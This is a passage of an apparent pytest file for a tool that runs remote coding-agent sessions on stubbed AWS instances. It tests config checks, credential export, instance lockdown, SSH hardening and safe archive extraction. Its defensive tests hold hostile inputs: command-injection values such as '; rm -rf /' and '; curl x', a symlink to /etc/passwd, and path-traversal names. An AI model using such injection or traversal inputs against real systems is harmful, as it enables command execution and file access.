"""Remote sessions, the computer's side (remote.py) and their settings: AWS stubbed, nothing launched."""

import io
import json
import re
import tarfile
import tempfile
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import boto3
import pytest
from botocore.stub import Stubber

from cactus import remote as remote_module
from cactus.config import Config, ChannelConfig, Layout, RemoteConfig, parse_channel, parse_remote
from cactus.remote import (
    OPEN_STATUSES,
    STATUS_LAUNCHED,
    Bundle,
    Connection,
    RemoteError,
    RemoteState,
    bootstrap_script,
    decode,
    encode,
    export_credentials,
    extract_records,
    launch_instance,
    list_states,
    load_state,
    pending_notices,
    publish_notices,
    remote_config,
)

EXPIRY = datetime(2030, 1, 1, 12, 0, tzinfo=timezone.utc)


class TestSettings:
    def test_off_by_default(self):
        config = Config._from_dict({})
        assert not config.remote.enabled and not config.channel.enabled
        assert (config.remote.max_hours, config.remote.idle_minutes, config.remote.done_minutes) == (8, 15, 5)
        assert config.remote.agent_permissions is None and config.remote.spot is True  # ask with a channel
        assert config.remote.end_with_credentials is False and config.remote.public_subnet is False

    def test_parsed(self):
        config = Config._from_dict({
            "remote": {"profile": "sandbox", "region": "eu-west-1", "instance_type": "t4g.large", "max_hours": 12,
                       "idle_minutes": 30, "done_minutes": 10, "agent_permissions": "all", "subnet": "subnet-0123abcd",
                       "security_group": "sg-0123abcd", "spot": False,
                       "end_with_credentials": True, "public_subnet": True},
            "channel": {"type": "telegram", "agent_replies": False, "totp": True, "voice": True},
        })
        assert config.remote == RemoteConfig(profile="sandbox", region="eu-west-1", instance_type="t4g.large",
                                             subnet="subnet-0123abcd",
                                             security_group="sg-0123abcd", spot=False, max_hours=12, idle_minutes=30,
                                             done_minutes=10, agent_permissions="all", end_with_credentials=True,
                                             public_subnet=True)
        assert config.channel == ChannelConfig(type="telegram", notify=False, agent_replies=False, totp=True,
                                                voice=True)  # notify: a local session's chat, off unless asked

    @pytest.mark.parametrize("value, message", [
        ({"profile": "bad profile"}, "remote.profile"),
        ({"max_hours": 0}, "remote.max_hours"),
        ({"max_hours": 37}, "remote.max_hours"),
        ({"idle_minutes": True}, "remote.idle_minutes"),
        ({"done_minutes": 0}, "remote.done_minutes"),
        ({"agent_permissions": "root"}, "remote.agent_permissions"),
        ({"renew": True}, "unknown keys"),
        ({"subnet": "vpc-1"}, "remote.subnet"),
        ({"instance_type": "large"}, "remote.instance_type"),
        ({"token": "x"}, "unknown keys"),
        ({"stack": "x"}, "unknown keys"),
        ({"security_group": "default"}, "remote.security_group"),
    ])  # credentials and instance_profile, the role way's: a warning, not an error (test_config.TestRetiredKeys)
    def test_remote_refused(self, value, message):
        with pytest.raises(ValueError, match=message):
            parse_remote(value)

    def test_channel_never_holds_the_token(self):
        with pytest.raises(ValueError, match="cactus setup channel"):
            parse_channel({"type": "telegram", "token": "123:abc"})
        with pytest.raises(ValueError, match="channel.type"):
            parse_channel({"type": "teams"})


class TestConfigAsJson:
    def test_round_trip(self, tmp_path):
        config = Config._from_dict({
            "profiles": ["dev", "prod"],
            "policies": {"default": {"managed": ["ReadOnlyAccess"]},
                         "rules": [{"match": ["prod"], "managed": ["ViewOnlyAccess"]}]},
            "egress": {"mode": "allowlist", "allow": ["example.com"]},
            "budget": {"agent_tokens": 1000},
            "remote": {"profile": "sandbox"}, "channel": {"type": "telegram"},
        })
        again = decode(Config, json.loads(json.dumps(encode(config))))
        assert again == config


def frozen(token):
    return SimpleNamespace(access_key="AKIA", secret_key="secret", token=token)  # fake  # pragma: allowlist secret


class FakeSession:
    def __init__(self, token=None, expiry=None, sts=None):
        self.credentials = SimpleNamespace(get_frozen_credentials=lambda: frozen(token), _expiry_time=expiry)
        self._sts = sts

    def get_credentials(self):
        return self.credentials

    def client(self, name):
        return self._sts


class TestCredentials:
    def test_temporary_ones_as_they_are(self):
        exported = export_credentials("dev", 8, lambda profile_name: FakeSession(token="tok", expiry=EXPIRY))
        assert exported == {"Version": 1, "AccessKeyId": "AKIA", "SecretAccessKey": "secret", "SessionToken": "tok",  # a test fixture, not a credential  # pragma: allowlist secret
                            "Expiration": EXPIRY.isoformat()}

    def test_long_term_keys_are_never_sent(self):
        sts = boto3.client("sts", region_name="us-east-1", aws_access_key_id="x", aws_secret_access_key="y")
        stub = Stubber(sts)
        stub.add_response("get_session_token", {"Credentials": {
            "AccessKeyId": "ASIATEMPEXAMPLE00", "SecretAccessKey": "s", "SessionToken": "t", "Expiration": EXPIRY}},
            {"DurationSeconds": 8 * 3600 + 1800})
        with stub:
            exported = export_credentials("iam-user", 8, lambda profile_name: FakeSession(token=None, sts=sts))
        assert exported["AccessKeyId"] == "ASIATEMPEXAMPLE00" and exported["SessionToken"] == "t"


class TestIamUserPolicies:
    """An IAM user's session token cannot read IAM on the instance: its named policies are read here."""

    DOCUMENT = {"Version": "2012-10-17", "Statement": [{"Sid": "S", "Effect": "Allow", "Action": "sqs:*", "Resource": "*"}]}

    def iam(self):
        iam = boto3.client("iam", region_name="us-east-1", aws_access_key_id="x", aws_secret_access_key="y")
        stub = Stubber(iam)
        arn = "arn:aws:iam::aws:policy/AmazonSQSFullAccess"
        stub.add_response("get_policy", {"Policy": {"Arn": arn, "DefaultVersionId": "v3"}}, {"PolicyArn": arn})
        stub.add_response("get_policy", {"Policy": {"Arn": arn, "DefaultVersionId": "v3"}}, {"PolicyArn": arn})
        stub.add_response("get_policy_version", {"PolicyVersion": {"Document": json.dumps(self.DOCUMENT)}},
                          {"PolicyArn": arn, "VersionId": "v3"})
        return iam, stub

    def test_only_long_term_keys_count(self):
        sessions = {"iam-user": FakeSession(token=None), "sso": FakeSession(token="tok", expiry=EXPIRY)}
        assert remote_module.long_term_profiles(["sso", "iam-user"], sessions.__getitem__) == ["iam-user"]

    def test_named_policies_go_as_statements_first_in_the_rules(self, tmp_path):
        inline = tmp_path / "extra.json"
        inline.write_text(json.dumps({"Version": "2012-10-17", "Statement": [
            {"Effect": "Allow", "Action": "sns:Publish", "Resource": "*"}]}))
        config = Config._from_dict({"policies": {"default": {"managed": ["readonly", "AmazonSQSFullAccess"],
                                                             "inline": str(inline)}}})
        bundle = Bundle(public=tmp_path / "public", secret=tmp_path / "secret")
        sent = remote_config(config, ["dev"], bundle, "r1")
        iam, stub = self.iam()
        with stub:
            remote_module.resolve_named_here(sent, config, ["dev"], {"dev": "111111111111"}, bundle, "r1",
                                             lambda profile: SimpleNamespace(client=lambda name: iam))
        shipped = json.loads((bundle.public / "files" / "named-dev.json").read_text())
        # The named policy's statements (Sid dropped) and the inline file's: what the session layer would hold.
        assert shipped["Statement"] == [{"Effect": "Allow", "Action": "sqs:*", "Resource": "*"},
                                        {"Effect": "Allow", "Action": "sns:Publish", "Resource": "*"}]
        from cactus.policies import select_spec
        spec = select_spec("dev", sent.policies)
        assert spec.managed == ["readonly"]
        assert str(spec.inline_file) == "/home/admin/cactus-remote/r1/files/named-dev.json"
        assert select_spec("other", sent.policies).managed == ["readonly", "AmazonSQSFullAccess"]  # only that profile
        assert any("read here" in note for note in bundle.notes)

    def test_readonly_alone_needs_no_iam(self, tmp_path):
        config = Config._from_dict({})
        bundle = Bundle(public=tmp_path / "public", secret=tmp_path / "secret")
        sent = remote_config(config, ["dev"], bundle, "r1")
        remote_module.resolve_named_here(sent, config, ["dev"], {"dev": "111111111111"}, bundle, "r1",
                                         lambda profile: pytest.fail("no IAM call for readonly"))
        assert sent.policies.rules == [] and not (bundle.public / "files").exists()


class TestRemoteConfig:
    def test_paths_replaced_and_computer_settings_left_out(self, tmp_path):
        inline = tmp_path / "extra.json"
        inline.write_text("{}")
        token = tmp_path / "gh-token"
        token.write_text("ghp_x")
        config = Config._from_dict({
            "profiles": ["dev-*"],
            "policies": {"default": {"managed": ["ReadOnlyAccess"], "inline": str(inline)}},
            "git": {"credentials": [{"host": "github.com", "token_file": str(token)}], "clone": True},
            "analysis": {"auto_minutes": 5},
            "channel": {"type": "telegram"},
        })
        bundle = Bundle(public=tmp_path / "public", secret=tmp_path / "secret")
        result = remote_config(config, ["dev-a"], bundle, "r20300101-000000-abcdef")
        assert result.profiles == ["dev-a"] and result.agent_cli and not result.git.clone
        assert result.analysis.auto_minutes == 0 and not result.channel.notify
        assert str(result.policies.default.inline_file).startswith("/home/admin/cactus-remote/r20300101-000000-abcdef/files/")
        assert str(result.git.credentials[0].token_file).startswith("/run/cactus/r20300101-000000-abcdef/files/")
        assert (bundle.secret / "files").is_dir() and not list((bundle.public / "files").glob("*token*"))
        assert config.policies.default.inline_file == inline  # the computer's config is left as it was

    def test_the_users_dockerfile_stays_here_and_the_instance_cleans_nothing(self, tmp_path):
        """Built on this computer only (it runs as root at the build); the instance's prepared image stays."""
        config = Config._from_dict({"dockerfile": "py"})
        bundle = Bundle(public=tmp_path / "public", secret=tmp_path / "secret")
        result = remote_config(config, ["dev"], bundle, "r1")
        assert result.dockerfile is None and not result.cleanup.auto
        assert any("dockerfile py is not built on the instance" in note for note in bundle.notes)
        assert config.dockerfile == "py" and config.cleanup.auto  # the computer's config is left as it was
        decoded = remote_module.decode(Config, json.loads(json.dumps(remote_module.encode(result))))
        assert decoded.cleanup.auto is False and decoded.dockerfile is None

    def test_the_exfiltration_guard_goes_as_resolved_here(self, tmp_path):
        """The instance gets the level this computer showed, not one worked out again there."""
        config = Config._from_dict({"egress": "allowlist"})
        result = remote_config(config, ["dev"], Bundle(public=tmp_path, secret=tmp_path), "r1")
        assert result.egress.exfiltration_guard == "account" and config.egress.exfiltration_guard is None
        assert decode(Config, encode(result)).exfiltration_guard == "account"


class TestInstance:
    def test_bootstrap(self):
        script = bootstrap_script(480, public_key="ssh-ed25519 AAAAC3Nz cactus-remote")
        assert script.startswith("#!/bin/bash") and "shutdown -h +480" in script
        assert "DOCKER-USER -d 169.254.169.254 -j DROP" in script
        # The only way in comes first: no Systems Manager agent, no Instance Connect key lookup, this key alone.
        lockdown = script.index("snap remove --purge amazon-ssm-agent")
        assert lockdown < script.index("apt-get update")
        assert "snap wait system seed.loaded" in script and "for package in amazon-ssm-agent ec2-instance-connect" in script
        assert "DPkg::Lock::Timeout" in script and "another way in is still there" in script  # waited for, then checked
        assert "echo 'ssh-ed25519 AAAAC3Nz cactus-remote' > /home/admin/.ssh/authorized_keys" in script
        assert "AuthorizedKeysCommand none" in script and "PasswordAuthentication no" in script
        assert "install -y -q docker.io git python3-venv nodejs npm\n" in script  # Instance Connect not installed

    def test_launch_parameters(self):
        session = boto3.Session(region_name="eu-west-1", aws_access_key_id="x", aws_secret_access_key="y")
        ec2, ssm = session.client("ec2"), session.client("ssm")
        config = Config._from_dict({"remote": {"profile": "sandbox", "max_hours": 4}})
        found = remote_module.Resources(subnet="subnet-0123abcd", vpc="vpc-0123abcd",
                                        security_group="sg-0123456789abcdef0", endpoint="eice-0123456789abcdef0")
        stub_ec2, stub_ssm = Stubber(ec2), Stubber(ssm)
        stub_ec2.add_response("describe_instance_types", {"InstanceTypes": [
            {"InstanceType": "t3.large", "ProcessorInfo": {"SupportedArchitectures": ["x86_64"]}}]})
        stub_ssm.add_response("get_parameter", {"Parameter": {"Value": "ami-0123456789abcdef0"}}, {
            "Name": "/aws/service/debian/release/13/latest/amd64"})
        stub_ec2.add_response("describe_images", {"Images": [{"RootDeviceName": "/dev/sda1"}]})
        captured = {}

        def run_instances(**kwargs):
            captured.update(kwargs)
            return {"Instances": [{"InstanceId": "i-0123456789abcdef0"}]}

        clients = {"ec2": ec2, "ssm": ssm}
        fake = SimpleNamespace(client=lambda name: clients[name])
        with stub_ec2, stub_ssm:
            ec2.run_instances = run_instances
            key = "arn:aws:kms:eu-west-1:123456789012:key/0123abcd-0000-4000-8000-000000000001"
            assert launch_instance(fake, config, found, "r1", "abc", "ssh-ed25519 AAAA x", key) == "i-0123456789abcdef0"
        assert captured["MetadataOptions"] == {"HttpTokens": "required", "HttpPutResponseHopLimit": 1,
                                               "HttpEndpoint": "enabled"}
        assert captured["BlockDeviceMappings"][0]["Ebs"]["Encrypted"] is True
        assert captured["BlockDeviceMappings"][0]["Ebs"]["KmsKeyId"].endswith("000000000001")  # the user's own key
        assert captured["InstanceInitiatedShutdownBehavior"] == "stop"
        assert "KeyName" not in captured
        interface = captured["NetworkInterfaces"][0]
        assert interface["Groups"] == ["sg-0123456789abcdef0"] and interface["SubnetId"] == "subnet-0123abcd"
        assert interface["AssociatePublicIpAddress"] is False  # never a public address, unless in a public subnet
        assert interface["Ipv6AddressCount"] == 0
        found.ssh_from = "10.0.1.0/24"
        stub_ec2.add_response("describe_instance_types", {"InstanceTypes": [
            {"InstanceType": "t3.large", "ProcessorInfo": {"SupportedArchitectures": ["x86_64"]}}]})
        stub_ssm.add_response("get_parameter", {"Parameter": {"Value": "ami-0123456789abcdef0"}})
        stub_ec2.add_response("describe_images", {"Images": [{"RootDeviceName": "/dev/sda1"}]})
        with stub_ec2, stub_ssm:
            launch_instance(fake, config, found, "r1", "abc", "ssh-ed25519 AAAA x", key)
        assert captured["NetworkInterfaces"][0]["AssociatePublicIpAddress"] is True
        assert "--dport 22 ! -s 10.0.1.0/24 -j DROP" in captured["UserData"]
        assert "shutdown -h +240" in captured["UserData"] and "faster-whisper" not in captured["UserData"]
        assert "IamInstanceProfile" not in captured  # no role, except the role way's
        assert "ssh-ed25519 AAAA x" in captured["UserData"]
        # Spot by default, persistent so that it stops (and can start again) instead of being terminated.
        assert captured["InstanceMarketOptions"] == {"MarketType": "spot", "SpotOptions": {
            "SpotInstanceType": "persistent", "InstanceInterruptionBehavior": "stop"}}

    def test_a_subnet_of_the_users_must_be_private_with_a_way_out(self):
        ec2 = boto3.client("ec2", region_name="eu-west-1", aws_access_key_id="x", aws_secret_access_key="y")

        def tables(route):
            return {"RouteTables": [{"Routes": [{"DestinationCidrBlock": "0.0.0.0/0", **route}] if route else []}]}

        for route, outcome in (({"GatewayId": "igw-0123abcd"}, "public subnet"), (None, "no way out"),
                               ({"NatGatewayId": "nat-0123456789abcdef0"}, None)):
            stub = Stubber(ec2)
            stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0123abcd", "VpcId": "vpc-0123abcd"}]})
            stub.add_response("describe_route_tables", tables(route))
            with stub:
                if outcome:
                    with pytest.raises(RemoteError, match=outcome):
                        remote_module.check_subnet(ec2, "subnet-0123abcd")
                else:
                    assert remote_module.check_subnet(ec2, "subnet-0123abcd") == ("vpc-0123abcd", False)

    def test_a_public_subnet_only_when_the_user_allows_it(self):
        ec2 = boto3.client("ec2", region_name="eu-west-1", aws_access_key_id="x", aws_secret_access_key="y")
        stub = Stubber(ec2)
        stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0123abcd", "VpcId": "vpc-0123abcd"}]})
        stub.add_response("describe_route_tables", {"RouteTables": [{"Routes": [
            {"DestinationCidrBlock": "0.0.0.0/0", "GatewayId": "igw-0123abcd"}]}]})
        with stub:
            assert remote_module.check_subnet(ec2, "subnet-0123abcd", public_allowed=True) == ("vpc-0123abcd", True)

    def test_a_public_address_comes_with_a_firewall_that_lets_in_the_endpoint_only(self):
        script = bootstrap_script(60, public_key="ssh-ed25519 AAAA k", ssh_from="10.0.1.0/24")
        boot = script.split("<<'BOOT'")[1].split("\nBOOT\n")[0]
        assert "iptables -I INPUT -p tcp --dport 22 ! -s 10.0.1.0/24 -j DROP" in boot  # at every boot
        assert "--dport 22" not in bootstrap_script(60, public_key="ssh-ed25519 AAAA k")
        with pytest.raises(RemoteError):
            bootstrap_script(60, ssh_from="10.0.1.0/24; curl x")

    def test_ssh_config_refuses_every_forwarding(self, tmp_path):
        def run(command, **kwargs):
            Path(command[-1]).write_text("private")
            Path(command[-1] + ".pub").write_text("ssh-ed25519 AAAA cactus")
            return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")

        connection = Connection(tmp_path, "i-0123456789abcdef0", "sandbox", "eu-west-1", session=None,
                                endpoint="eice-0123456789abcdef0", run=run)
        with pytest.raises(RemoteError, match="key is missing"):
            connection.prepare()  # the key is made before the instance, for its user data
        assert remote_module.session_key(tmp_path, run=run) == "ssh-ed25519 AAAA cactus"
        connection.prepare()
        text = connection.config_file.read_text()
        for line in ("ForwardAgent no", "ClearAllForwardings yes", "IdentityAgent none", "PermitLocalCommand no",
                     "ec2-instance-connect open-tunnel --instance-id %h --instance-connect-endpoint-id "
                     "eice-0123456789abcdef0 --remote-port %p", "--profile sandbox --region eu-west-1"):
            assert line in text
        assert connection.config_file.stat().st_mode & 0o777 == 0o600
        for instance, endpoint in (("i-0123; rm -rf /", "eice-0123456789abcdef0"), ("i-0123456789abcdef0", "x; y")):
            with pytest.raises(RemoteError):
                Connection(tmp_path, instance, "sandbox", "eu-west-1", session=None, endpoint=endpoint)

    def test_nothing_is_sent_while_another_way_in_remains(self):
        answers = iter([b"agent-installed\nchecked\n", b"checked\n", b""])
        connection = SimpleNamespace(ssh=lambda script, check=True: SimpleNamespace(stdout=next(answers)))
        assert remote_module.other_ways_in(connection) == ["agent-installed"]
        assert remote_module.other_ways_in(connection) == []
        assert remote_module.other_ways_in(connection) == ["the check did not run"]

    def test_the_aws_cli_must_open_tunnels(self, monkeypatch):
        monkeypatch.setattr(remote_module.shutil, "which", lambda tool: f"/usr/bin/{tool}")
        old = lambda *a, **k: SimpleNamespace(stdout="aws-cli/2.11.27 Python/3.11", stderr="")  # noqa: E731
        with pytest.raises(RemoteError, match="2.12"):
            remote_module.check_tools(run=old)
        remote_module.check_tools(run=lambda *a, **k: SimpleNamespace(stdout="aws-cli/2.33.2 Python/3.13", stderr=""))


def make_tar(entries):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, kind, data in entries:
            info = tarfile.TarInfo(name)
            if kind == "file":
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
            elif kind == "dir":
                info.type = tarfile.DIRTYPE
                tar.addfile(info)
            elif kind == "link":
                info.type = tarfile.SYMTYPE
                info.linkname = data
                tar.addfile(info)
    return buffer.getvalue()


def test_extract_records_keeps_to_the_session(tmp_path):
    data = make_tar([("s1", "dir", None), ("s1/meta.json", "file", b"{}"), ("s1/journal/a.jsonl", "file", b"x"),
                     ("s1/evil", "link", "/etc/passwd"), ("../escape", "file", b"x"), ("/abs", "file", b"x"),
                     ("other/meta.json", "file", b"x")])
    assert extract_records(data, tmp_path / "sessions", "s1") == 2
    assert sorted(p.relative_to(tmp_path).as_posix() for p in (tmp_path / "sessions").rglob("*") if p.is_file()) == [
        "sessions/s1/journal/a.jsonl", "sessions/s1/meta.json"]
    assert not (tmp_path / "escape").exists() and not (tmp_path / "sessions" / "s1" / "evil").exists()


def test_the_report_is_made_here_once_the_records_are_back(layout, monkeypatch):
    """The instance scans nothing: --scan after= is honoured here, waiting what is left of it since the end."""
    from cactus import remote, session as session_module
    scheduled = []
    monkeypatch.setattr(session_module, "schedule_report",
                        lambda directory, session_id, delay, *a, **kw: scheduled.append((session_id, delay)) or "ok")
    directory = layout.sessions / "cactus-abc"
    directory.mkdir(parents=True)
    ended = (datetime.now(timezone.utc) - timedelta(minutes=8)).isoformat()
    meta = {"session_id": "cactus-abc", "start_time": ended, "end_time": ended, "profiles": [], "accounts": {},
            "roles": {}, "workspace_path": "/w", "start_options": {"report_after": 20}}
    (directory / "meta.json").write_text(json.dumps(meta))
    assert remote.report_when_back(layout, "cactus-abc") == "ok" and scheduled == [("cactus-abc", 12)]
    meta["start_options"] = {"report_after": 0}
    (directory / "meta.json").write_text(json.dumps(meta))
    assert remote.report_when_back(layout, "cactus-abc") is None
    (directory / "report.md").write_text("done")
    assert remote.report_when_back(layout, "cactus-abc") is None and len(scheduled) == 1


def test_a_brought_back_record_names_this_computers_folder(tmp_path):
    """The report and the Web UI show the folder the work came back to, not the instance's copy of it."""
    from cactus.remote import localise_record
    meta = tmp_path / "meta.json"
    meta.write_text(json.dumps({"session_id": "s1", "workspace_path": "/home/admin/cactus-remote/r1/work/proj"}))
    localise_record(meta, "/home/me/proj")
    assert json.loads(meta.read_text()) == {"session_id": "s1", "workspace_path": "/home/me/proj"}
    for unreadable in ("not json", "[1, 2]"):  # left as it is: the record is the instance's writing
        meta.write_text(unreadable)
        localise_record(meta, "/home/me/proj")
        assert meta.read_text() == unreadable
    link = tmp_path / "link.json"
    link.symlink_to(meta)
    localise_record(link, "/home/me/proj")
    assert link.is_symlink() and meta.read_text() == "[1, 2]"


class TestNotices:
    def test_until_fetched(self, layout):
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status=STATUS_LAUNCHED, instance_id="i-0123456789abcdef0",
                            launched_at="2030-01-01T10:00:00+00:00")
        state.save(layout)
        assert [s.id for s in list_states(layout)] == [state.id]
        assert "cactus stop /w/proj" in pending_notices(layout)[0]
        assert publish_notices(layout) == 1 and publish_notices(layout) == 0  # once
        record = json.loads(layout.notifications.read_text().splitlines()[-1])
        assert record["kind"] == "remote" and record["session_id"] == state.id
        state = load_state(layout, state.id)
        state.status = "fetched"
        state.save(layout)
        assert pending_notices(layout) == [] and "fetched" not in OPEN_STATUSES

    def test_ids_checked(self, layout):
        with pytest.raises(RemoteError):
            load_state(layout, "../../etc")


class TestHandoff:
    def test_finds_the_newest_conversation(self, layout):
        import os

        from cactus.agents import CLAUDE_CODE, CODEX
        from cactus.remote import find_handoff

        assert find_handoff(layout, "h1", CLAUDE_CODE) is None
        projects = layout.agent_data_dir("h1", CLAUDE_CODE) / "projects" / "-workspaces-proj"
        projects.mkdir(parents=True)
        old, new = "0123abcd-0000-4000-8000-000000000001", "0123abcd-0000-4000-8000-000000000002"
        (projects / f"{old}.jsonl").write_text("{}")
        (projects / f"{new}.jsonl").write_text("{}")
        os.utime(projects / f"{old}.jsonl", (1, 1))
        found = find_handoff(layout, "h1", CLAUDE_CODE)
        assert found.thread_id == new and found.files[0][0] == f"projects/-workspaces-proj/{new}.jsonl"
        sessions = layout.agent_data_dir("h1", CODEX) / "sessions" / "2030" / "01" / "01"
        sessions.mkdir(parents=True)
        (sessions / f"rollout-2030-01-01T10-00-00-{new}.jsonl").write_text("{}")
        assert find_handoff(layout, "h1", CODEX).thread_id == new


class TestResources:
    """What an instance is launched with: the config's, the stack's, or made at the first start."""

    def session(self, ec2, outputs=None):
        cfn = SimpleNamespace(describe_stacks=lambda StackName: {"Stacks": [{"Outputs": [
            {"OutputKey": k, "OutputValue": v} for k, v in (outputs or {}).items()]}]} if outputs is not None
            else (_ for _ in ()).throw(__import__("botocore").exceptions.ClientError({"Error": {"Code": "ValidationError"}}, "DescribeStacks")))
        return SimpleNamespace(client=lambda name: {"ec2": ec2, "cloudformation": cfn}[name])

    def ec2(self):
        return boto3.client("ec2", region_name="eu-west-1", aws_access_key_id="x", aws_secret_access_key="y")

    def test_a_subnet_is_always_needed(self):
        config = Config._from_dict({"remote": {"profile": "sandbox"}})
        with pytest.raises(RemoteError, match="remote.subnet"):
            remote_module.resources(self.session(self.ec2()), config)

    def subnet_answers(self, stub):
        stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0123abcd", "VpcId": "vpc-0123abcd"}]})
        stub.add_response("describe_route_tables", {"RouteTables": [{"Routes": [
            {"DestinationCidrBlock": "0.0.0.0/0", "NatGatewayId": "nat-0123456789abcdef0"}]}]})

    def endpoint_made(self, stub, instance_group="sg-0123456789abcdef0"):
        stub.add_response("describe_instance_connect_endpoints", {"InstanceConnectEndpoints": []})
        stub.add_response("describe_security_groups", {"SecurityGroups": []})  # no endpoint group of cactus's yet
        stub.add_response("create_security_group", {"GroupId": "sg-0eee000000000000e"})
        stub.add_response("revoke_security_group_egress", {"Return": True})
        stub.add_response("authorize_security_group_egress", {"Return": True}, {
            "GroupId": "sg-0eee000000000000e", "IpPermissions": [{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22,
                                                                  "UserIdGroupPairs": [{"GroupId": instance_group}]}]})
        stub.add_response("create_instance_connect_endpoint", {"InstanceConnectEndpoint": {
            "InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-in-progress"}})
        stub.add_response("describe_instance_connect_endpoints", {"InstanceConnectEndpoints": [{
            "InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-complete",
            "SecurityGroupIds": ["sg-0eee000000000000e"]}]})

    def test_the_group_and_the_endpoint_are_made_at_the_first_start(self):
        ec2 = self.ec2()
        config = Config._from_dict({"remote": {"profile": "sandbox", "subnet": "subnet-0123abcd"}})
        stub = Stubber(ec2)
        self.subnet_answers(stub)
        stub.add_response("describe_security_groups", {"SecurityGroups": []})
        stub.add_response("create_security_group", {"GroupId": "sg-0123456789abcdef0"})
        stub.add_response("revoke_security_group_egress", {"Return": True})
        stub.add_response("authorize_security_group_egress", {"Return": True})
        self.endpoint_made(stub)
        stub.add_response("describe_security_groups", {"SecurityGroups": [{"GroupId": "sg-0123456789abcdef0"}]})
        stub.add_response("authorize_security_group_ingress", {"Return": True}, {
            "GroupId": "sg-0123456789abcdef0", "IpPermissions": [{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22,
                                                                  "UserIdGroupPairs": [{"GroupId": "sg-0eee000000000000e"}]}]})
        with stub:
            found = remote_module.resources(self.session(ec2), config, say=lambda _: None)
        stub.assert_no_pending_responses()
        assert (found.subnet, found.security_group, found.endpoint) == (
            "subnet-0123abcd", "sg-0123456789abcdef0", "eice-0123456789abcdef0")

    def endpoint_lets_out(self, stub, egress=None):
        """The user's endpoint's group: by default AWS's own way out, everything to everywhere."""
        stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0123abcd",
                                                            "CidrBlock": "10.0.1.0/24"}]})
        everywhere = [{"IpProtocol": "-1", "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}]
        stub.add_response("describe_security_groups", {"SecurityGroups": [
            {"GroupId": "sg-0eee1111", "IpPermissionsEgress": everywhere if egress is None else egress}]})

    def test_a_users_endpoint_that_cannot_reach_the_instances_gets_a_rule_for_the_session(self):
        ec2 = self.ec2()
        existing = {"InstanceConnectEndpoints": [{"InstanceConnectEndpointId": "eice-0123456789abcdef0",
                                                  "State": "create-complete", "SecurityGroupIds": ["sg-0eee1111"]}]}
        for egress, added in (
                ([{"IpProtocol": "tcp", "FromPort": 443, "ToPort": 443, "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}], True),
                ([{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "10.0.0.0/16"}]}], False),
                ([{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "10.0.2.0/24"}]}], True),
                ([{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22,
                   "UserIdGroupPairs": [{"GroupId": "sg-0123456789abcdef0"}]}], False)):
            stub = Stubber(ec2)
            stub.add_response("describe_instance_connect_endpoints", existing)
            stub.add_response("describe_security_groups", {"SecurityGroups": []})  # not cactus's
            self.endpoint_lets_out(stub, egress)
            if added:
                rule = {"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22,
                        "UserIdGroupPairs": [{"GroupId": "sg-0123456789abcdef0"}]}
                stub.add_response("authorize_security_group_egress", {"Return": True},
                                  {"GroupId": "sg-0eee1111", "IpPermissions": [rule]})
            stub.add_response("describe_instance_connect_endpoints", existing)
            with stub:
                found = remote_module.instance_connect_endpoint(ec2, "vpc-0123abcd", "subnet-0123abcd",
                                                                "sg-0123456789abcdef0", say=lambda _: None)
            stub.assert_no_pending_responses()
            assert found[3] == ("sg-0eee1111" if added else None), egress

    def test_the_endpoint_rule_goes_with_the_last_session_that_needs_it(self, tmp_path):
        layout = Layout(base=tmp_path / ".cactus")
        rule = ["sg-0eee1111", "sg-0123456789abcdef0"]
        for name, status in (("r20260101-100000-aaaaaa", "launched"), ("r20260101-110000-bbbbbb", "destroyed")):
            RemoteState(id=name, workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1", status=status,
                        endpoint_rule=list(rule)).save(layout)
        revoked = []
        ec2 = SimpleNamespace(revoke_security_group_egress=lambda **kw: revoked.append(kw))
        session = SimpleNamespace(client=lambda name: ec2)
        second = remote_module.load_state(layout, "r20260101-110000-bbbbbb")
        assert remote_module.release_endpoint_rule(layout, second, session) is False and revoked == []
        first = remote_module.load_state(layout, "r20260101-100000-aaaaaa")
        first.status = "destroyed"
        first.save(layout)
        assert remote_module.release_endpoint_rule(layout, first, session) is True
        assert revoked == [{"GroupId": "sg-0eee1111", "IpPermissions": [{"IpProtocol": "tcp", "FromPort": 22,
                                                                         "ToPort": 22, "UserIdGroupPairs": [
                                                                             {"GroupId": "sg-0123456789abcdef0"}]}]}]

    def test_a_group_of_the_users_lets_in_the_endpoint_only(self):
        ec2 = self.ec2()
        config = Config._from_dict({"remote": {"profile": "sandbox", "subnet": "subnet-0123abcd",
                                               "security_group": "sg-0123abcd"}})
        existing = {"InstanceConnectEndpoints": [{"InstanceConnectEndpointId": "eice-0123456789abcdef0",
                                                  "State": "create-complete", "SecurityGroupIds": ["sg-0eee1111"]}]}
        for rules, outcome in (
                ([{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}],
                 "lets in more"),
                ([], "needs one inbound rule"),
                ([{"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "UserIdGroupPairs": [{"GroupId": "sg-0eee1111"}]}],
                 None)):
            stub = Stubber(ec2)
            self.subnet_answers(stub)
            stub.add_response("describe_instance_connect_endpoints", existing)
            stub.add_response("describe_security_groups", {"SecurityGroups": []})  # the endpoint is not cactus's
            self.endpoint_lets_out(stub)
            stub.add_response("describe_instance_connect_endpoints", existing)
